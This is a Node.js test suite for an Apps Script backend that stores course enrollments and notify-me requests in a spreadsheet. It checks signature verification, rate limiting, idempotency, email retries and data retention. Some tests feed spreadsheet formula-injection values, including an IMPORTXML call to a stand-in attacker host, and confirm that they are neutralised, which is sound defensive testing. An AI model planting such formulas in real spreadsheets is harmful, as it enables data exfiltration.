'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');
const { createEnvelope } = require('../lib/apps-script');

const SECRET = 'apps-script-test-secret-that-is-longer-than-thirty-two-characters';

class FakeProperties {
  constructor(values = {}) { this.values = { ...values }; }
  getProperty(key) { return Object.hasOwn(this.values, key) ? String(this.values[key]) : null; }
  setProperty(key, value) { this.values[key] = String(value); return this; }
  deleteProperty(key) { delete this.values[key]; return this; }
  getProperties() { return { ...this.values }; }
}

class FakeRange {
  constructor(sheet, row, column, rows = 1, columns = 1) {
    this.sheet = sheet;
    this.row = row;
    this.column = column;
    this.rows = rows;
    this.columns = columns;
  }
  getValues() {
    return Array.from({ length: this.rows }, (_, r) =>
      Array.from({ length: this.columns }, (_, c) => {
        const source = this.sheet.rows[this.row - 1 + r] || [];
        return source[this.column - 1 + c] === undefined ? '' : source[this.column - 1 + c];
      })
    );
  }
  setValues(values) {
    values.forEach((source, r) => {
      const rowIndex = this.row - 1 + r;
      if (!this.sheet.rows[rowIndex]) this.sheet.rows[rowIndex] = [];
      source.forEach((value, c) => {
        this.sheet.rows[rowIndex][this.column - 1 + c] = value;
      });
    });
    return this;
  }
  setValue(value) {
    return this.setValues([[value]]);
  }
  createTextFinder(needle) {
    const range = this;
    return {
      matchEntireCell() { return this; },
      findNext() {
        for (let r = 0; r < range.rows; r += 1) {
          const source = range.sheet.rows[range.row - 1 + r] || [];
          if (String(source[range.column - 1] || '') === String(needle)) {
            const rowNumber = range.row + r;
            return { getRow() { return rowNumber; } };
          }
        }
        return null;
      }
    };
  }
}

class FakeSheet {
  constructor(name, rows = []) {
    this.name = name;
    this.rows = rows.map((row) => [...row]);
    this.frozenRows = 0;
  }
  getLastRow() { return this.rows.length; }
  getLastColumn() { return this.rows.reduce((max, row) => Math.max(max, row.length), 0); }
  getRange(row, column, rows = 1, columns = 1) {
    return new FakeRange(this, row, column, rows, columns);
  }
  appendRow(row) { this.rows.push([...row]); return this; }
  setFrozenRows(value) { this.frozenRows = value; }
  deleteRow(row) { this.rows.splice(row - 1, 1); }
}

class FakeSpreadsheet {
  constructor() { this.sheets = new Map(); }
  getSheetByName(name) { return this.sheets.get(name) || null; }
  insertSheet(name) {
    const sheet = new FakeSheet(name);
    this.sheets.set(name, sheet);
    return sheet;
  }
  addSheet(name, headers) {
    const sheet = new FakeSheet(name, [headers]);
    this.sheets.set(name, sheet);
    return sheet;
  }
}

function createHarness() {
  const properties = new FakeProperties({
    CDA_SUBMISSIONS_ENABLED: 'true',
    CDA_PRIVACY_APPROVED: 'true',
    CDA_SPREADSHEET_ID: 'sheet-test-id',
    CDA_WEBHOOK_SECRET: SECRET,
    CDA_STAFF_EMAIL: 'registration@csda.edu.ph',
    CDA_SENDER_NAME: 'Creative Digital Arts',
    CDA_PRIVACY_POLICY_URL: 'https://privacy.csda-course-registration.ph/notice',
    CDA_PRIVACY_NOTICE_VERSION: '2027-01',
    CDA_DATA_RETENTION_DAYS: '120'
  });
  const spreadsheet = new FakeSpreadsheet();
  const state = {
    mail: [],
    mailHook: null,
    lockAcquisitions: 0,
    logs: []
  };

  const utilities = {
    Charset: { UTF_8: 'UTF-8' },
    computeHmacSha256Signature(value, key) {
      return [...crypto.createHmac('sha256', key).update(value, 'utf8').digest()];
    },
    base64EncodeWebSafe(bytes) {
      return Buffer.from(bytes).toString('base64url');
    },
    base64DecodeWebSafe(value) {
      return [...Buffer.from(value, 'base64url')];
    },
    newBlob(bytes) {
      return { getDataAsString() { return Buffer.from(bytes).toString('utf8'); } };
    },
    getUuid() { return crypto.randomUUID(); }
  };

  const context = vm.createContext({
    console: {
      log(message) { state.logs.push(String(message)); },
      error(message) { state.logs.push(String(message)); }
    },
    PropertiesService: { getScriptProperties: () => properties },
    SpreadsheetApp: {
      openById(id) {
        if (id !== 'sheet-test-id') throw new Error('sheet not found');
        return spreadsheet;
      }
    },
    LockService: {
      getScriptLock() {
        return {
          tryLock() { state.lockAcquisitions += 1; return true; },
          releaseLock() {}
        };
      }
    },
    MailApp: {
      sendEmail(message) {
        state.mail.push({ ...message });
        if (state.mailHook) state.mailHook(message);
      }
    },
    ScriptApp: {
      getProjectTriggers() { return []; },
      deleteTrigger() {},
      newTrigger() {
        return {
          timeBased() { return this; },
          everyHours() { return this; },
          everyDays() { return this; },
          atHour() { return this; },
          create() { return this; }
        };
      }
    },
    ContentService: {
      MimeType: { JSON: 'application/json' },
      createTextOutput(content) {
        return {
          content,
          setMimeType() { return this; },
          getContent() { return this.content; }
        };
      }
    },
    Utilities: utilities
  });

  const sourcePath = path.join(__dirname, '..', 'apps-script', 'Code.gs');
  const source = fs.readFileSync(sourcePath, 'utf8') + `
    globalThis.__cdaTest = {
      getStatus: doGet,
      enrollmentHeaders: CDA_ENROLLMENT_HEADERS,
      notifyHeaders: CDA_NOTIFY_HEADERS,
      verifyEnvelope: cdaVerifyEnvelope_,
      processEnrollment: cdaProcessEnrollment_,
      processNotify: cdaProcessNotify_,
      retryEmails: retryFailedCdaEmails,
      purgeExpired: purgeExpiredCdaRecords,
      enforceRate: cdaEnforceRate_,
      sheetCell: cdaSheetCell_,
      ensureSheet: cdaEnsureSheet_,
      updateDelivery: cdaUpdateEnrollmentDelivery_
    };
  `;
  vm.runInContext(source, context, { filename: 'Code.gs' });
  const api = context.__cdaTest;
  spreadsheet.addSheet('enrollments', [...api.enrollmentHeaders]);
  spreadsheet.addSheet('notifyme', [...api.notifyHeaders]);
  return { api, properties, spreadsheet, state, context };
}

function enrollmentData(overrides = {}) {
  return {
    requestId: crypto.randomUUID(),
    payloadHash: '0'.repeat(64),
    studentName: 'Sample Student',
    grade: 'Grade 5',
    mode: 'Online',
    term: 'Term 1: Graphic Design',
    guardianName: 'Sample Guardian',
    guardianPhone: '0917 123 4567',
    guardianEmail: 'guardian@example.test',
    notes: 'Test only',
    siblingName: '',
    siblingGrade: '',
    plan: 'full',
    planInstallments: 1,
    quotedTotal: 4000,
    discounts: { earlyBird: false, trial: false, sibling: false, friend: false },
    guardianAttestation: true,
    consentVersion: '2027-01',
    consentedAt: new Date().toISOString(),
    retentionDays: 120,
    source: 'creative-digital-arts-vercel',
    abuse: { networkKey: 'a'.repeat(32), contactKey: 'b'.repeat(32) },
    ...overrides
  };
}

function notifyData(overrides = {}) {
  return {
    requestId: crypto.randomUUID(),
    payloadHash: '1'.repeat(64),
    guardianName: 'Sample Guardian',
    guardianPhone: '0917 123 4567',
    guardianEmail: 'guardian@example.test',
    interest: 'Term 2: Digital Illustration',
    consentVersion: '2027-01',
    consentedAt: new Date().toISOString(),
    retentionDays: 120,
    source: 'creative-digital-arts-vercel',
    abuse: { networkKey: 'c'.repeat(32), contactKey: 'd'.repeat(32) },
    ...overrides
  };
}

test('Apps Script readiness requires both collection and privacy switches', () => {
  const { api, properties } = createHarness();
  const status = () => JSON.parse(api.getStatus().getContent());

  assert.equal(status().enabled, true);
  assert.equal(status().service, 'creative-digital-arts-intake');
  assert.doesNotMatch(status().service, /h01/i);
  properties.setProperty('CDA_PRIVACY_APPROVED', 'false');
  assert.equal(status().enabled, false);
  properties.setProperty('CDA_PRIVACY_APPROVED', 'true');
  properties.setProperty('CDA_SUBMISSIONS_ENABLED', 'false');
  assert.equal(status().enabled, false);
});

test('Apps Script verifies Vercel HMAC, freshness, consent configuration and source', () => {
  const { api, properties } = createHarness();
  const data = notifyData();
  const now = Date.now();
  data.consentedAt = new Date(now).toISOString();
  const envelope = createEnvelope('notify', data, SECRET, now);
  const verified = api.verifyEnvelope(JSON.stringify(envelope));
  assert.equal(verified.requestId, data.requestId);
  assert.equal(verified.action, 'notify');

  const tampered = { ...envelope, signature: envelope.signature.slice(0, -1) + (envelope.signature.endsWith('A') ? 'B' : 'A') };
  assert.throws(() => api.verifyEnvelope(JSON.stringify(tampered)), (error) => error.code === 'INVALID_SIGNATURE');

  const old = now - 10 * 60 * 1000;
  const staleData = notifyData({ consentedAt: new Date(old).toISOString() });
  const stale = createEnvelope('notify', staleData, SECRET, old);
  assert.throws(() => api.verifyEnvelope(JSON.stringify(stale)), (error) => error.code === 'STALE_REQUEST');

  const wrongConsentData = notifyData({ consentVersion: 'old-version' });
  const wrongConsent = createEnvelope('notify', wrongConsentData, SECRET, Date.now());
  assert.throws(() => api.verifyEnvelope(JSON.stringify(wrongConsent)), (error) => error.code === 'INVALID_CONSENT');

  properties.setProperty('CDA_WEBHOOK_SECRET', 'replace-with-a-dedicated-random-secret-at-least-32-characters');
  assert.throws(() => api.verifyEnvelope(JSON.stringify(envelope)), (error) => error.code === 'SERVER_CONFIG_ERROR');
  properties.setProperty('CDA_WEBHOOK_SECRET', SECRET);
  properties.setProperty('CDA_PRIVACY_POLICY_URL', 'https://school.example.org/privacy');
  assert.throws(() => api.verifyEnvelope(JSON.stringify(envelope)), (error) => error.code === 'SERVER_CONFIG_ERROR');
});

test('Apps Script neutralizes spreadsheet formulas while preserving booleans and numbers', () => {
  const { api } = createHarness();
  for (const value of ['=SUM(A1:A2)', '+cmd', '-10+20', '@IMPORTXML']) {
    assert.equal(api.sheetCell(value), `'${value}`);
  }
  assert.equal(api.sheetCell('normal text'), 'normal text');
  assert.equal(api.sheetCell(true), true);
  assert.equal(api.sheetCell(42), 42);
});

test('shared Script Properties rate limit applies across invocations and by purpose', () => {
  const { api } = createHarness();
  const abuse = { networkKey: 'e'.repeat(32), contactKey: 'f'.repeat(32) };
  for (let i = 0; i < 5; i += 1) api.enforceRate(abuse, 'enrollment', 5);
  assert.throws(() => api.enforceRate(abuse, 'enrollment', 5), (error) => error.code === 'RATE_LIMITED');
  assert.doesNotThrow(() => api.enforceRate(abuse, 'notify', 8));
});

test('notify-me is locked, idempotent, guardian-only, and sends no email', () => {
  const { api, spreadsheet, state } = createHarness();
  const data = notifyData();
  const first = api.processNotify(data);
  const second = api.processNotify(data);
  assert.throws(
    () => api.processNotify({ ...data, guardianName: 'Changed Guardian', payloadHash: '2'.repeat(64) }),
    (error) => error.code === 'IDEMPOTENCY_CONFLICT'
  );
  const sheet = spreadsheet.getSheetByName('notifyme');

  assert.equal(first.stored, true);
  assert.equal(first.duplicate, false);
  assert.equal(second.duplicate, true);
  assert.equal(second.reference, first.reference);
  assert.equal(sheet.rows.length, 2, 'header plus exactly one stored row');
  assert.equal(state.mail.length, 0, 'notify-me must send no immediate email');

  const header = sheet.rows[0];
  const row = sheet.rows[1];
  assert.equal(row[header.indexOf('guardian_name')], 'Sample Guardian');
  assert.equal(row[header.indexOf('interest')], 'Term 2: Digital Illustration');
  assert.equal(header.includes('student_name'), false);
  assert.ok(state.lockAcquisitions >= 2);
});

test('enrollment appends before mail, records partial failure, and duplicate does not resend', () => {
  const { api, spreadsheet, state } = createHarness();
  const sheet = spreadsheet.getSheetByName('enrollments');
  const data = enrollmentData({ studentName: '=IMPORTXML("https://attacker.test")' });
  state.mailHook = (message) => {
    assert.equal(sheet.rows.length, 2, 'durable row must exist before any email attempt');
    if (message.to === data.guardianEmail) throw new Error('simulated guardian mail failure');
  };

  const first = api.processEnrollment(data);
  const mailAfterFirst = state.mail.length;
  const second = api.processEnrollment(data);
  const header = sheet.rows[0];
  const row = sheet.rows[1];

  assert.equal(first.stored, true);
  assert.equal(first.parentEmailStatus, 'failed');
  assert.equal(first.staffEmailStatus, 'sent');
  assert.equal(second.duplicate, true);
  assert.equal(state.mail.length, mailAfterFirst, 'duplicate request must not resend mail');
  assert.equal(sheet.rows.length, 2, 'duplicate request must not append a row');
  assert.equal(row[header.indexOf('status')], 'saved_email_partial');
  assert.equal(row[header.indexOf('guardian_attestation')], true);
  assert.equal(row[header.indexOf('program_term')], 'Term 1: Graphic Design');
  assert.equal(row[header.indexOf('student_name')], "'=IMPORTXML(\"https://attacker.test\")");
  assert.equal(header.includes('student_email'), false);
  assert.deepEqual(state.mail.map((message) => message.to), [
    'registration@csda.edu.ph',
    'guardian@example.test'
  ]);
});

test('failed enrollment email is retried without resending the successful recipient', () => {
  const { api, spreadsheet, state } = createHarness();
  const data = enrollmentData();
  state.mailHook = (message) => {
    if (message.to === data.guardianEmail) throw new Error('first attempt fails');
  };
  api.processEnrollment(data);
  assert.equal(state.mail.length, 2);

  state.mailHook = null;
  api.retryEmails();
  assert.equal(state.mail.length, 3, 'only the failed guardian delivery should retry');
  assert.equal(state.mail.at(-1).to, data.guardianEmail);

  const sheet = spreadsheet.getSheetByName('enrollments');
  const header = sheet.rows[0];
  const row = sheet.rows[1];
  assert.equal(row[header.indexOf('parent_email_status')], 'sent');
  assert.equal(row[header.indexOf('staff_email_status')], 'sent');
  assert.equal(row[header.indexOf('email_attempts')], 2);
  assert.equal(row[header.indexOf('status')], 'saved_emails_sent');
});

test('exact header schema rejects extra or changed columns', () => {
  const { api, spreadsheet } = createHarness();
  const sheet = spreadsheet.getSheetByName('notifyme');
  sheet.rows[0].push('unexpected_extra_column');
  assert.throws(
    () => api.ensureSheet(spreadsheet, 'notifyme', api.notifyHeaders, false),
    (error) => error.code === 'SCHEMA_MISMATCH'
  );
});

test('delivery update relocates a row by request ID after concurrent row deletion', () => {
  const { api, spreadsheet } = createHarness();
  const first = enrollmentData();
  const second = enrollmentData({
    requestId: crypto.randomUUID(),
    abuse: { networkKey: '1'.repeat(32), contactKey: '2'.repeat(32) }
  });
  api.processEnrollment(first);
  api.processEnrollment(second);
  const sheet = spreadsheet.getSheetByName('enrollments');
  sheet.deleteRow(2); // second request shifts from row 3 to row 2

  api.updateDelivery(sheet, 3, {
    status: 'saved_email_partial',
    parent: 'failed',
    staff: 'sent',
    attempts: 2,
    attemptedAt: new Date().toISOString(),
    error: 'parent:failed'
  }, second.requestId);

  const header = sheet.rows[0];
  const row = sheet.rows[1];
  assert.equal(row[header.indexOf('request_id')], second.requestId);
  assert.equal(row[header.indexOf('parent_email_status')], 'failed');
  assert.equal(row[header.indexOf('staff_email_status')], 'sent');
});

test('retention purge removes expired rows from both isolated tabs even when collection is off', () => {
  const { api, properties, spreadsheet } = createHarness();
  const old = new Date(Date.now() - 121 * 24 * 60 * 60 * 1000).toISOString();
  const fresh = new Date().toISOString();
  for (const [name, headers] of [
    ['enrollments', api.enrollmentHeaders],
    ['notifyme', api.notifyHeaders]
  ]) {
    const sheet = spreadsheet.getSheetByName(name);
    const oldRow = Array(headers.length).fill('');
    const freshRow = Array(headers.length).fill('');
    oldRow[headers.indexOf('request_id')] = crypto.randomUUID();
    oldRow[headers.indexOf('received_at')] = old;
    freshRow[headers.indexOf('request_id')] = crypto.randomUUID();
    freshRow[headers.indexOf('received_at')] = fresh;
    sheet.appendRow(oldRow);
    sheet.appendRow(freshRow);
    if (name === 'enrollments') {
      const activeRow = Array(headers.length).fill('');
      activeRow[headers.indexOf('request_id')] = crypto.randomUUID();
      activeRow[headers.indexOf('received_at')] = old;
      activeRow[headers.indexOf('status')] = 'saved_sending_email';
      activeRow[headers.indexOf('last_email_attempt_at')] = new Date().toISOString();
      sheet.appendRow(activeRow);
    }
  }

  properties.setProperty('CDA_PRIVACY_APPROVED', 'false');
  properties.setProperty('CDA_SUBMISSIONS_ENABLED', 'false');
  api.purgeExpired();
  const enrollments = spreadsheet.getSheetByName('enrollments');
  assert.equal(enrollments.rows.length, 3, 'fresh and actively sending rows remain');
  assert.equal(enrollments.rows[2][enrollments.rows[0].indexOf('status')], 'saved_sending_email');
  assert.equal(spreadsheet.getSheetByName('notifyme').rows.length, 2);
});
